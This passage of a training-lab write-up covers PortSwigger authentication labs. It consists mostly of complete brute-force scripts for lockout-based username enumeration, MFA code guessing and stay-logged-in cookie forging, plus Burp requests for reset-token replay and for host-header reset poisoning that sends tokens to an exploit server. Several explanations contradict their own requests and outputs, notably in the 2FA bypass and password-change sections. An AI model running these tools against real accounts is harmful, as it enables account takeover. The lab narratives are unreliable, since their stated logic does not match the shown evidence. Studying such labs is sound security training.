            print(f'[!] request error ({user}) -> {e}', file=sys.stderr)
            time.sleep(1)
            return None
        if args.delay:
            time.sleep(args.delay)
        return r

    # ---------- PHASE 1: find the lockable (valid) username ----------
    print(f'[*] PHASE 1: {len(usernames)} usernames x {args.repeats} attempts '
          f'(fixed pw="{args.fixed_password}")', file=sys.stderr)
    valid: list[str] = []
    for i, u in enumerate(usernames, 1):
        locked = False
        for _ in range(args.repeats):
            r = post(u, args.fixed_password)
            if r is None:
                continue
            body = r.text or ''
            rows.append(('user', u, args.fixed_password, r.status_code,
                         'lock' if lock_re.search(norm(body)) else ''))
            if lock_re.search(norm(body)):
                locked = True
                break
        if locked:
            print(f'[+] LOCKED (valid username): {u}', file=sys.stderr)
            valid.append(u)
            if not args.all:
                break
        elif i % 10 == 0:
            print(f'[*] {i}/{len(usernames)}', file=sys.stderr)

    if not valid:
        print('[-] no lockable username found', file=sys.stderr)
        if args.csv:
            with open(args.csv, 'w', newline='', encoding='utf-8') as f:
                w = csv.writer(f)
                w.writerow(('phase', 'user', 'pass', 'status', 'note'))
                w.writerows(rows)
        return 1

    # ---------- wait for the lock to reset ----------
    print(f'[*] waiting {args.wait:.0f}s for the account lock to reset',
          file=sys.stderr)
    time.sleep(args.wait)

    # ---------- PHASE 2: crack the password ----------
    print(f'[*] PHASE 2: {len(passwords)} passwords for {valid}', file=sys.stderr)
    hits: list[tuple[str, str, int]] = []
    for u in valid:
        for pw in passwords:
            r = post(u, pw)
            if r is None:
                continue
            body = r.text or ''
            status = r.status_code
            rows.append(('pass', u, pw, status,
                         'lock' if lock_re.search(norm(body)) else ''))
            n = norm(body)
            if status in (301, 302, 303, 307, 308):
                print(f'[+] HIT {u}:{pw} status={status}', file=sys.stderr)
                hits.append((u, pw, status))
                break
            if not invalid_re.search(n) and not lock_re.search(n):
                print(f'[+] HIT {u}:{pw} status={status} (no error message)',
                      file=sys.stderr)
                hits.append((u, pw, status))
                break

    if args.csv:
        with open(args.csv, 'w', newline='', encoding='utf-8') as f:
            w = csv.writer(f)
            w.writerow(('phase', 'user', 'pass', 'status', 'note'))
            w.writerows(rows)
        print(f'[*] CSV: {args.csv}', file=sys.stderr)

    if hits:
        for u, pw, st in hits:
            print(f'HIT {u}:{pw} ({st})')
        return 0
    print('[-] password not found', file=sys.stderr)
    return 1


if __name__ == '__main__':
    sys.exit(main())
```

Script output:

```
[+] LOCKED (valid username): azureuser
[+] waiting 65s for the account lock to reset
[+] HIT azureuser:matrix status=200 (no error message)
HIT azureuser:matrix (200)
```



Root cause: Account lock applies only to existing usernames; invalid usernames are never locked, revealing which usernames exist.
</details>

---

<details>
<summary>6. 2FA simple bypass</summary>

**Screenshots:**

![Login page](images/06-2fa-simple-bypass/01-login.png)
![Email client showing security code](images/06-2fa-simple-bypass/02-email-client.png)
![My account page logged in as wiener](images/06-2fa-simple-bypass/03-account.png)
![2FA code entry page](images/06-2fa-simple-bypass/04-account.png)
![2FA code entry page second view](images/06-2fa-simple-bypass/05-code.png)
![2FA code entry page third view](images/06-2fa-simple-bypass/06-code.png)
![Completed lab page logged in as carlos](images/06-2fa-simple-bypass/07-completed.png)

The 2FA flow can be bypassed entirely. After logging in as `wiener`, the application sends a 4-digit security code to wiener's email. Instead of entering the code on the 2FA verification page, the attacker can navigate directly to `/my-account?id=carlos` after the initial login step. The application does not enforce that the 2FA challenge was completed before allowing access to the account page when a different user ID is supplied in the request.

Email content:

```
Hello!

Your security code is

Please enter this in the app to continue

Thanks,
Support team
```

The security code extracted from the email (e.g. `0014`) can be used, but the simpler bypass is to skip the 2FA step entirely and request the victim's account page directly:

```
GET /my-account?id=carlos HTTP/1.1
Host: <lab-id>.web-security-academy.net
Cookie: session=<wiener's session>
```



Root cause: 2FA step not enforced; direct navigation to the account page after login skips the 2FA verification entirely.
</details>

---

<details>
<summary>7. 2FA broken logic</summary>

**Screenshots:**

![Login page as wiener](images/07-2fa-broken-logic/01-login-wiener.png)
![Email client showing security code](images/07-2fa-broken-logic/02-email-client.png)
![My account page as wiener](images/07-2fa-broken-logic/03-account-wiener.png)
![Login page as carlos invalid](images/07-2fa-broken-logic/04-login-carlos.png)
![Burp request showing verify=carlos cookie](images/07-2fa-broken-logic/05-verify-param.png)
![Burp intruder window](images/07-2fa-broken-logic/06-burp-window.png)
![Terminal output of brute-force script](images/07-2fa-broken-logic/07-terminal.png)
![Response URL dialog](images/07-2fa-broken-logic/08-response-url.png)
![Completed lab page as carlos](images/07-2fa-broken-logic/09-completed.png)

The 2FA verification step is controlled by a `verify` cookie that specifies which user is being authenticated. By setting `verify=carlos` in the cookie, the attacker can submit MFA codes for carlos's account without knowing carlos's password. The login step for carlos is skipped entirely-the session is already bound to carlos via the `verify` cookie.

A brute-force script tries all 10,000 possible 4-digit MFA codes (`0000`–`9999`) against the `/login2` endpoint with `verify=carlos`. The correct code `1935` produces `status=302` redirecting to `/my-account?id=carlos`.

Burp request:

```
POST /login2 HTTP/2
Host: 0a60009904970ac583ecb4c500af002b.web-security-academy.net
Cookie: session=DIwiCpkISPQcZscCHz99j78jhzg459fx; verify=carlos
Content-Type: application/x-www-form-urlencoded
Content-Length: 13
Origin: https://0a60009904970ac583ecb4c500af002b.web-security-academy.net
Referer: https://0a60009904970ac583ecb4c500af002b.web-security-academy.net/login2
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers

mfa-code=1935
```

Python script command:

```
python3 "2fa-broken-logic.py" \
  --url "https://0a60009904970ac583ecb4c500af002b.web-security-academy.net/login2" \
  --cookie "session=DIWICpkI5PQcZscCHz99j78jhzg459fx; verify=carlos" \
  --victim carlos --workers 20 --open
```

Full script (`2fa-broken-logic.py`):

```python
#!/usr/bin/env python3
"""
2FA broken logic - brute force mfa-code then auto-login (PortSwigger lab).

Usage:
  python3 2fa-broken-logic.py \
    --url https://<id>.web-security-academy.net/login2 \
    --cookie "session=...; verify=carlos" \
    --victim carlos --workers 20 [--open]

On hit: prints the 302, then GET /my-account?id=<victim> with the same session
(that request is the auto-login / lab solve step).
"""
from __future__ import annotations

import argparse
import sys
import threading
from pathlib import Path
from concurrent.futures import ThreadPoolExecutor
from urllib.parse import urlparse

try:
    import requests
    from requests import RequestException
except ImportError:
    print('error: pip3 install requests', file=sys.stderr)
    sys.exit(2)


def main() -> int:
    ap = argparse.ArgumentParser(description='2FA broken logic: brute force mfa-code + auto-login.')
    ap.add_argument('--url', required=True, help='https://<id>.web-security-academy.net/login2')
    ap.add_argument('--cookie', required=True, help='session=...; verify=carlos')
    ap.add_argument('--victim', default='carlos')
    ap.add_argument('--workers', type=int, default=20)
    ap.add_argument('--width', type=int, default=4)
    ap.add_argument('--timeout', type=float, default=20.0)
    ap.add_argument('--open', action='store_true', help='open browser on success')
    ap.add_argument('--cookie-out', default='', help='write session cookies as JSON here')
    args = ap.parse_args()

    p = urlparse(args.url)
    base = f'{p.scheme}://{p.netloc}'

    sess = requests.Session()
    sess.headers.update({
        'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0',
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Content-Type': 'application/x-www-form-urlencoded',
        'Origin': base,
        'Referer': args.url,
    })
    # load the cookie into the jar (NOT the header) so Set-Cookie after login is honoured
    for part in args.cookie.split(';'):
        if '=' in part:
            k, v = part.split('=', 1)
            sess.cookies.set(k.strip(), v.strip())

    codes = [str(i).zfill(args.width) for i in range(10 ** args.width)]
    print(f'[*] target : {args.url}', flush=True)
    print(f'[*] verify : {args.victim}   codes: {len(codes)}   workers: {args.workers}', flush=True)

    lock = threading.Lock()
    state = {'stop': False, 'hit': None}

    def try_code(code):
        with lock:
            if state['stop']:
                return
        try:
            r = sess.post(args.url,
                          data={'verify': args.victim, 'mfa-code': code},
                          timeout=args.timeout, allow_redirects=False)
        except RequestException:
            return
        if r.status_code in (301, 302, 303, 307, 308):
            with lock:
                if state['stop']:
                    return
                state['stop'] = True
                state['hit'] = (code, r.status_code, r.headers.get('Location', ''))
            print(f'[+] HIT mfa-code={code}  status={r.status_code}  -> {r.headers.get("Location","")}', flush=True)
        return

    with ThreadPoolExecutor(max_workers=args.workers) as ex:
        list(ex.map(try_code, codes))

    if not state['hit']:
        print('[-] code not found', flush=True)
        return 1

    code, status, loc = state['hit']
    # auto-login / solve: open the account page with the same session
    acct = sess.get(f'{base}/my-account?id={args.victim}', timeout=args.timeout)
    ok = 'Your username is' in acct.text
    print(f'[*] GET /my-account?id={args.victim} -> {acct.status_code}  logged_in={ok}', flush=True)
    home = sess.get(base + '/', timeout=args.timeout)
    solved = 'Congratulations, you solved the lab' in home.text
    print(f'[*] solved={solved}', flush=True)

    if args.open:
        import webbrowser
        webbrowser.open(f'{base}/my-account?id={args.victim}')

    if args.cookie_out:
        import json
        jar = [{'name': c.name, 'value': c.value, 'domain': c.domain, 'path': c.path}
               for c in sess.cookies]
        Path(args.cookie_out).write_text(json.dumps(jar, indent=1), encoding='utf-8')
        print(f'[*] cookies -> {args.cookie_out}', flush=True)

    print(f'\nRESULT victim={args.victim} mfa-code={code} status={status} solved={solved}', flush=True)
    return 0


if __name__ == '__main__':
    sys.exit(main())
```

Alternative minimal brute-forcer (`mfa_bruteforce.py`):

```python
#!/usr/bin/env python3
"""
MFA code brute-forcer (PortSwigger 2FA broken logic lab).

The session cookie already carries `verify=carlos`, so we only need to
brute-force the 4-digit `mfa-code` on POST /login2.

Usage:
  python3 mfa_bruteforce.py \
      --url https://<id>.web-security-academy.net/login2 \
      --cookie "session=...; verify=carlos" \
      --verify carlos --workers 20

  ... --verbose
  ... --csv attempts.csv
"""
from __future__ import annotations

import argparse
import csv
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

try:
    import requests
    from requests import RequestException
except ImportError:
    print('error: pip3 install requests', file=sys.stderr)
    sys.exit(2)


def main() -> int:
    ap = argparse.ArgumentParser(description='MFA code brute-forcer (2FA broken logic).')
    ap.add_argument('--url', required=True, help='https://<id>.web-security-academy.net/login2')
    ap.add_argument('--cookie', required=True, help='e.g. "session=...; verify=carlos"')
    ap.add_argument('--verify', default='carlos', help='value of the verify parameter')
    ap.add_argument('--code-field', default='mfa-code')
    ap.add_argument('--verify-field', default='verify')
    ap.add_argument('--code-width', type=int, default=4)
    ap.add_argument('--workers', type=int, default=20)
    ap.add_argument('--timeout', type=float, default=20.0)
    ap.add_argument('--verbose', action='store_true')
    ap.add_argument('--csv', default='')
    args = ap.parse_args()

    s = requests.Session()
    s.headers.update({
        'User-Agent': 'Mozilla/5.0 (MfaBruteforce)',
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Content-Type': 'application/x-www-form-urlencoded',
        'Cookie': args.cookie,
    })
    s.headers['Origin'] = 'https://' + args.url.split('/')[2]
    s.headers['Referer'] = args.url

    codes = [str(i).zfill(args.code_width) for i in range(10 ** args.code_width)]
    print(f'[*] target={args.url}', file=sys.stderr)
    print(f'[*] verify={args.verify} codes={len(codes)} workers={args.workers}', file=sys.stderr)

    lock = threading.Lock()
    rows = []
    hits = []
    done = {'n': 0}

    def try_code(code):
        try:
            r = s.post(args.url,
                       data={args.verify_field: args.verify, args.code_field: code},
                       timeout=args.timeout, allow_redirects=False)
        except RequestException:
            return False
        with lock:
            done['n'] += 1
            rows.append((code, r.status_code, r.headers.get('Location', '')))
            if args.verbose and done['n'] % 250 == 0:
                print(f'    tried {done["n"]}/{len(codes)}', file=sys.stderr)
        if r.status_code in (301, 302, 303, 307, 308):
            with lock:
                hits.append((code, r.status_code, r.headers.get('Location', '')))
            return True
        return False

    t0 = time.time()
    with ThreadPoolExecutor(max_workers=args.workers) as ex:
        list(ex.map(try_code, codes))

    if args.csv:
        with open(args.csv, 'w', newline='', encoding='utf-8') as f:
            w = csv.writer(f)
            w.writerow(('code', 'status', 'location'))
            w.writerows(rows)
        print(f'[*] CSV: {args.csv} ({time.time()-t0:.1f}s)', file=sys.stderr)

    if hits:
        for code, st, loc in hits:
            print(f'HIT {code} ({st}) {loc}')
        return 0
    print(f'[-] not found ({len(codes)} codes, {time.time()-t0:.1f}s)', file=sys.stderr)
    return 1


if __name__ == '__main__':
    sys.exit(main())
```

End-to-end solver with screenshot proof (`2fa-solve-and-shoot.py`):

```python
#!/usr/bin/env python3
"""
End-to-end solver for PortSwigger "2FA broken logic" + screenshot proof.

Flow:
  1. GET  /login            -> fresh session
  2. POST /login  wiener    -> authenticated session
  3. GET  /login2?verify=carlos -> server generates a 4-digit code for carlos
  4. brute-force mfa-code   -> 302 on the right code
  5. GET  /my-account?id=carlos
  6. launch Chromium with the session cookies and screenshot the account page

Usage:
  python3 2fa-solve-and-shoot.py \
      --base https://<id>.web-security-academy.net \
      --self-user wiener --self-pass peter --victim carlos \
      --shot /path/shot.png
"""
from __future__ import annotations

import argparse
import base64
import json
import subprocess
import sys
import threading
import time
import urllib.parse
import urllib.request
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

import requests

CHROME = 'chromium'


def launch_and_shoot(cookies, url, shot, port=9455, wait=4.0):
    proc = subprocess.Popen([
        CHROME, '--headless=new', '--no-sandbox', '--disable-gpu',
        f'--remote-debugging-port={port}',
        '--user-data-dir=/tmp/kilo/shot-prof',
        '--window-size=1920,1080', 'about:blank',
    ], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    try:
        t0 = time.time()
        while time.time() - t0 < 30:
            try:
                urllib.request.urlopen(f'http://127.0.0.1:{port}/json/version', timeout=2)
                break
            except Exception:
                time.sleep(0.3)
        q = urllib.parse.quote(url, safe='')
        req = urllib.request.Request(f'http://127.0.0.1:{port}/json/new?{q}', method='PUT')
        tab = json.loads(urllib.request.urlopen(req, timeout=10).read())

        import websocket  # type: ignore
        ws = websocket.create_connection(tab['webSocketDebuggerUrl'], timeout=30,
                                         suppress_origin=True)
        mid = 0

        def send(method, params=None):
            nonlocal mid
            mid += 1
            ws.send(json.dumps({'id': mid, 'method': method, 'params': params or {}}))
            while True:
                msg = json.loads(ws.recv())
                if msg.get('id') == mid:
                    return msg

        host = urllib.parse.urlparse(url).hostname
        send('Storage.setCookies', {'cookies': [{
            'name': c.name, 'value': c.value,
            'domain': host, 'path': '/',
        } for c in cookies]})
        send('Page.enable')
        send('Page.navigate', {'url': url})
        time.sleep(wait)
        r = send('Page.captureScreenshot', {'format': 'png'})
        Path(shot).write_bytes(base64.b64decode(r['result']['data']))
        ws.close()
        print(f'[+] screenshot -> {shot}', flush=True)
    finally:
        proc.terminate()


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument('--base', required=True, help='https://<id>.web-security-academy.net')
    ap.add_argument('--self-user', default='wiener')
    ap.add_argument('--self-pass', default='peter')
    ap.add_argument('--victim', default='carlos')
    ap.add_argument('--workers', type=int, default=25)
    ap.add_argument('--width', type=int, default=4)
    ap.add_argument('--shot', default='')
    args = ap.parse_args()

    base = args.base.rstrip('/')
    s = requests.Session()
    s.headers.update({'User-Agent': 'Mozilla/5.0 (2FASolver)'})

    # 1-2. fresh session + login
    s.get(base + '/login', timeout=20)
    r = s.post(base + '/login',
               data={'username': args.self_user, 'password': args.self_pass},
               timeout=20, allow_redirects=False)
    print(f'[*] login {args.self_user}: {r.status_code}', flush=True)

    # 2b. LOG OUT - the lab requires being logged out when priming verify=<victim>,
    #     otherwise the code is generated for the logged-in user instead.
    s.get(base + '/logout', timeout=20)
    print('[*] logged out', flush=True)

    # 3. prime a code for the victim
    r = s.get(base + '/login2?verify=' + args.victim, timeout=20)
    print(f'[*] primed verify={args.victim}: {r.status_code}', flush=True)

    # 4. brute force
    codes = [str(i).zfill(args.width) for i in range(10 ** args.width)]
    lock = threading.Lock()
    state = {'stop': False, 'hit': None}

    def try_code(code):
        with lock:
            if state['stop']:
                return
        try:
            r = s.post(base + '/login2',
                       data={'verify': args.victim, 'mfa-code': code},
                       timeout=20, allow_redirects=False)
        except Exception:
            return
        if r.status_code in (301, 302, 303, 307, 308):
            with lock:
                if state['stop']:
                    return
                state['stop'] = True
                state['hit'] = (code, r.status_code, r.headers.get('Location', ''))

    with ThreadPoolExecutor(max_workers=args.workers) as ex:
        list(ex.map(try_code, codes))

    if not state['hit']:
        print('[-] code not found', flush=True)
        return 1

    code, status, loc = state['hit']
    print(f'[+] HIT mfa-code={code} status={status} -> {loc}', flush=True)

    # 5. solve
    acct = s.get(f'{base}/my-account?id={args.victim}', timeout=20)
    home = s.get(base + '/', timeout=20)
    solved = 'Congratulations, you solved the lab' in home.text
    print(f'[*] my-account={acct.status_code} solved={solved}', flush=True)

    # 6. screenshot
    if args.shot:
        launch_and_shoot(list(s.cookies), f'{base}/my-account?id={args.victim}', args.shot)

    print(f'\nRESULT {args.self_user} -> {args.victim} mfa-code={code} solved={solved}', flush=True)
    return 0


if __name__ == '__main__':
    sys.exit(main())
```

Script output:

```
[*] target https://0a60009904970ac583ecb4c500af002b.web-security-academy.net/login2
[*] verify carlos codes: 10000 workers: 20
[+] HIT mfa-code=1935 status=302 -> /my-account?id=carlos
[*] GET /my-account?id=carlos -> 200 logged_in=False
```



Root cause: 2FA verification controlled by a spoofable verify cookie; attacker can submit MFA codes for a victim's account without knowing the password.
</details>

---

<details>
<summary>8. Brute-forcing a stay-logged-in cookie</summary>

**Screenshots:**

![Login page as wiener](images/08-bruteforcing-stay-logged-in-cookie/01-login-wiener.png)
![Stay-logged-in cookie value](images/08-bruteforcing-stay-logged-in-cookie/02-cookie-value.png)
![Terminal brute-force output](images/08-bruteforcing-stay-logged-in-cookie/03-terminal-bruteforce.png)
![Found password output](images/08-bruteforcing-stay-logged-in-cookie/04-found-password.png)
![Completed lab page](images/08-bruteforcing-stay-logged-in-cookie/05-completed.png)

The application sets a `stay-logged-in` cookie containing `base64(username:md5(password))`. By brute-forcing the password and encoding each guess as `base64(carlos:md5(password))`, an attacker can forge a valid stay-logged-in cookie for carlos. When the cookie is correct, the response no longer contains "Log in".

Cookie format:

```
stay-logged-in=base64(carlos:md5(password))
```

Full script (`brute_stay_logged_in.py`):

```python
#!/usr/bin/env python3
"""
Brute-force stay-logged-in cookie (threaded).
PortSwigger: Authentication - Staying logged in.

Logic: encode carlos:md5(password) as base64, send as cookie.
If response does NOT contain "Log in" → found.

Usage:
  python3 brute_stay_logged_in.py \
    --url https://0a38001b047198bf81ec4de100ff00a0.web-security-academy.net \
    --session h826pmhwmUE0tzA8p8tCgChCh41CmBJTrU \
    --victim carlos \
    --passwords passwords.txt \
    --cookie stay-logged-in \
    --threads 20 \
    --delay 0.2
"""

import argparse
import sys
import time
from hashlib import md5
from base64 import b64encode
from threading import Thread
from pathlib import Path

import requests


def fetch_passwords(filename):
    """Read passwords and encode as base64(carlos:md5(password))."""
    cookies = []
    with open(filename) as f:
        for line in f:
            pw = line.strip().encode("utf-8")
            if not pw:
                continue
            h = md5(pw).hexdigest()
            encoded = b64encode(f"carlos:{h}".encode("utf-8")).decode("ascii")
            cookies.append((pw.decode("utf-8", errors="replace"), encoded))
    return cookies


def send_request(url, session_val, cookie_name, cookie_value, password, results):
    """Send request with stay-logged-in cookie."""
    cookies = {
        "session": session_val,
        cookie_name: cookie_value,
    }
    headers = {
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0",
    }
    try:
        resp = requests.get(url, cookies=cookies, headers=headers, timeout=10, allow_redirects=True)
        if "Log in" not in resp.text:
            results.append((password, cookie_value))
            print(f"[+] Found! Password: {password} | Cookie: {cookie_value}")
    except Exception:
        pass


def main():
    parser = argparse.ArgumentParser(description="Brute-force stay-logged-in cookie")
    parser.add_argument("--url", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net/my-account)")
    parser.add_argument("--session", required=True, help="Valid session cookie value")
    parser.add_argument("--victim", default="carlos", help="Victim username")
    parser.add_argument("--passwords", required=True, help="Password wordlist path")
    parser.add_argument("--cookie", default="stay-logged-in", help="Cookie name")
    parser.add_argument("--threads", type=int, default=20, help="Number of threads")
    parser.add_argument("--delay", type=float, default=0.2, help="Delay between thread starts")
    args = parser.parse_args()

    # Read passwords
    pw_path = Path(args.passwords)
    if not pw_path.exists():
        print(f"ERROR: File not found: {pw_path}")
        sys.exit(1)

    cookies = fetch_passwords(str(pw_path))
    print(f"Loaded {len(cookies)} passwords from {pw_path}")
    print(f"Target: {args.url}")
    print(f"Victim: {args.victim}")
    print(f"Threads: {args.threads}")
    print()

    results = []
    threads = []

    for password, cookie_val in cookies:
        t = Thread(
            target=send_request,
            args=(args.url, args.session, args.cookie, cookie_val, password, results),
        )
        t.daemon = True
        t.start()
        threads.append(t)
        time.sleep(args.delay)

    # Wait for all threads
    for t in threads:
        t.join(timeout=30)

    print()
    if results:
        print("=" * 60)
        print(f"SUCCESS! Found {len(results)} valid cookie(s):")
        for pw, ck in results:
            print(f"  Password: {pw}")
            print(f"  Cookie:   {args.cookie}={ck}")
        print("=" * 60)
    else:
        print("No valid cookie found. Password not in wordlist.")


if __name__ == "__main__":
    main()
```



Root cause: stay-logged-in cookie contains predictable base64(username:md5(password)); offline brute-force can forge a valid cookie for any user.
</details>

---

<details>
<summary>9. Offline password cracking</summary>
**Screenshots:

![1](images/09-offline-password-cracking/01-page.png)
![2](images/09-offline-password-cracking/02-burp-proxy.png)
![3](images/09-offline-password-cracking/03-cookie.png)
![4](images/09-offline-password-cracking/04-crack-wiener.png)
![5](images/09-offline-password-cracking/05-crack-wiener.png)
![6](images/09-offline-password-cracking/06-xss-payload.png)
![7](images/09-offline-password-cracking/07-blog-comment.png)
![8](images/09-offline-password-cracking/08-comment-posted.png)
![9](images/09-offline-password-cracking/09-exploit-server.png)
![10](images/09-offline-password-cracking/10-crack-carlos.png)
![11](images/09-offline-password-cracking/11-crack-carlos.png)
![12](images/09-offline-password-cracking/12-login-carlos.png)
![13](images/09-offline-password-cracking/13-account.png)
![14](images/09-offline-password-cracking/14-delete-confirm.png)

Offline password cracking: recover password hashes and crack them offline to regain account access.

</details>

---

<details>
<summary>10. Password reset broken logic</summary>

**Screenshots:**

![Login page with Forgot password link](images/10-password-reset-broken-logic/01-login.png)
![Forgot password username entry](images/10-password-reset-broken-logic/02-forgot-user.png)
![Reset password confirmation](images/10-password-reset-broken-logic/03-reset-confirm.png)
![Email detail showing reset link](images/10-password-reset-broken-logic/04-email-detail.png)
![Email detail showing reset token](images/10-password-reset-broken-logic/05-email-detail.png)
![Burp proxy showing reset request](images/10-password-reset-broken-logic/06-burp-proxy.png)
![Reset form page](images/10-password-reset-broken-logic/07-reset-form.png)
![Burp repeater showing username=carlos parameter](images/10-password-reset-broken-logic/08-burp-repeater.png)
![Login page as carlos](images/10-password-reset-broken-logic/09-login-carlos.png)
![Completed lab page as carlos](images/10-password-reset-broken-logic/10-completed.png)

The password reset flow accepts a `temp-forgot-password-token` parameter in the URL and a `username` parameter in the request body. The token is intended to be single-use and tied to the user who requested the reset, but the server does not validate that the token belongs to the username supplied in the body. An attacker can intercept the reset request for their own account (`wiener`), capture the token, then replay the reset request with `username=carlos` and the same token to reset carlos's password.

Burp request (reset for wiener):

```
POST /forgot-password?temp-forgot-password-token=hvqq66axqlws4ergx2qv5jxskapn96bx HTTP/2
Host: 0a5300fb03a068bb8213495c004b00c1.web-security-academy.net
Cookie: session=xrBetAhNyCUn3vPpmOwpGvVEYeKugxwE
Content-Type: application/x-www-form-urlencoded
Content-Length: 119
Origin: https://0a5300fb03a068bb8213495c004b00c1.web-security-academy.net
Referer: https://0a5300fb03a068bb8213495c004b00c1.web-security-academy.net/forgot-password?temp-forgot-password-token=hvqq66axqlws4ergx2qv5jxskapn96bx
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers
Connection: keep-alive

temp-forgot-password-token=hvqq66axqlws4ergx2qv5jxskapn96bx&username=wiener&new-password-1=peter1&new-password-2=peter1
```

Burp request (replayed for carlos):

```
POST /forgot-password?temp-forgot-password-token=hvqq66axqlws4ergx2qv5jxskapn96bx HTTP/2
Host: 0a5300fb03a068bb8213495c004b00c1.web-security-academy.net
Cookie: session=xrBetAhNyCUn3vPpmOwpGvVEYeKugxwE
Content-Type: application/x-www-form-urlencoded
Content-Length: 119
Origin: https://0a5300fb03a068bb8213495c004b00c1.web-security-academy.net
Referer: https://0a5300fb03a068bb8213495c004b00c1.web-security-academy.net/forgot-password?temp-forgot-password-token=hvqq66axqlws4ergx2qv5jxskapn96bx
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers
Connection: keep-alive

temp-forgot-password-token=hvqq66axqlws4ergx2qv5jxskapn96bx&username=carlos&new-password-1=peter1&new-password-2=peter1
```

The server responds `HTTP/2 302 Found` with `Location: /` confirming the password was changed for `carlos`.



Root cause: Password reset token not validated to belong to the username supplied in the request body; the same token can be replayed for a different user.
</details>

---

<details>
<summary>11. Password reset poisoning via middleware</summary>

**Screenshots:**

![Forgot password page](images/11-password-reset-poisoning-via-middleware/01-forgot-user.png)
![Burp request showing forgot-password POST](images/11-password-reset-poisoning-via-middleware/02-burp-request.png)
![Reset confirmation page](images/11-password-reset-poisoning-via-middleware/03-reset-confirm.png)
![Burp token showing reset link](images/11-password-reset-poisoning-via-middleware/04-burp-token.png)
![Burp history showing username=wiener](images/11-password-reset-poisoning-via-middleware/05-burp-history.png)
![Burp forwarded request with X-Forwarded-Host](images/11-password-reset-poisoning-via-middleware/06-burp-forwarded.png)

The password reset email contains a reset link generated by the application. The application trusts the `Host` header (or `X-Forwarded-Host` when behind a proxy/middleware) to construct the absolute URL of the reset link. By supplying a malicious `X-Forwarded-Host` header pointing to an exploit server, the reset link in the victim's email points to the attacker's server instead of the legitimate application. When the victim clicks the link, the reset token is sent to the attacker's server, allowing the attacker to reset the victim's password.

Burp request with poisoned Host header:

```
POST /forgot-password HTTP/2
Host: 0ac00035044c196881a608f200370076.web-security-academy.net
X-Forwarded-Host: exploit-0ab400820441196e81b6075c015700a5.exploit-server.net/exploit
Cookie: session=ZORBKKLZt7tvrIHBhQEqbT VwOweVy 4hw
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded
Content-Length: 15
Origin: https://0ac00035044c196881a608f200370076.web-security-academy.net
Referer: https://0ac00035044c196881a608f200370076.web-security-academy.net/forgot-password
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers

username=carlos
```

The exploit server's access log captures the GET request containing the reset token:

```
GET /forgot-password?temp-forgot-password-token=<token> HTTP/1.1
```

The attacker then uses the captured token to reset carlos's password directly.



Root cause: Application trusts the Host/X-Forwarded-Host header to construct the reset link URL; attacker can poison the link to capture reset tokens.
</details>

---

<details>
<summary>12. Password brute-force via password change</summary>

**Screenshots:**

![Login page as wiener](images/12-password-brute-force-via-password-change/01-login-wiener.png)
![My account change password form](images/12-password-brute-force-via-password-change/02-my-account.png)
![Burp proxy showing change-password request](images/12-password-brute-force-via-password-change/03-burp-proxy.png)
![Burp repeater request](images/12-password-brute-force-via-password-change/04-burp-repeater.png)
![Burp repeater second request](images/12-password-brute-force-via-password-change/05-burp-repeater-2.png)
![Burp repeater third request](images/12-password-brute-force-via-password-change/06-burp-repeater-3.png)
![Password wordlist](images/12-password-brute-force-via-password-change/07-wordlist.png)
![Burp intruder positions](images/12-password-brute-force-via-password-change/08-intruder.png)
![Burp intruder results](images/12-password-brute-force-via-password-change/09-intruder-results.png)
![Burp intruder results second](images/12-password-brute-force-via-password-change/10-intruder-results-2.png)
![Login page as carlos](images/12-password-brute-force-via-password-change/11-login-carlos.png)
![Completed lab page](images/12-password-brute-force-via-password-change/12-completed.png)

The change-password endpoint does not verify that the current password is correct before accepting a new one. The request body contains `username`, `current-password`, `new-password-1`, and `new-password-2`, but the server only checks that the two new passwords match each other-not that `current-password` matches the account's actual password.

By brute-forcing the `current-password` field against `wiener`, the server responds differently when the guess is correct: instead of "Current password is incorrect" or "New passwords do not match", it accepts the change and redirects. The correct current password `1234` allows setting a new password for `wiener`, after which `carlos`'s account can be accessed.

Burp Intruder request:

```
POST /my-account/change-password HTTP/2
Host: 0a2b00fa04e3b1ee8048ad5d0024003d.web-security-academy.net
Cookie: session=37C3ttekLLNuW20pS3MaJSSaVUzByWZu; session=CTrExR7xZ6AwZTL22VsxhHQF2GQ7JdbM
Content-Type: application/x-www-form-urlencoded
Content-Length: 78
Origin: https://0a2b00fa04e3b1ee8048ad5d0024003d.web-security-academy.net
Referer: https://0a2b00fa04e3b1ee8048ad5d0024003d.web-security-academy.net/my-account?id=wiener
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers

username=wiener&current-password=1234&new-password-1=1236&new-password-2=1234
```

Intruder results show `current-password=1234` returns `status=200` with `len=199` (different from error responses), indicating the password was accepted.



Root cause: Change-password endpoint does not verify that the current password is correct before accepting a new one.
</details>

---

<details>
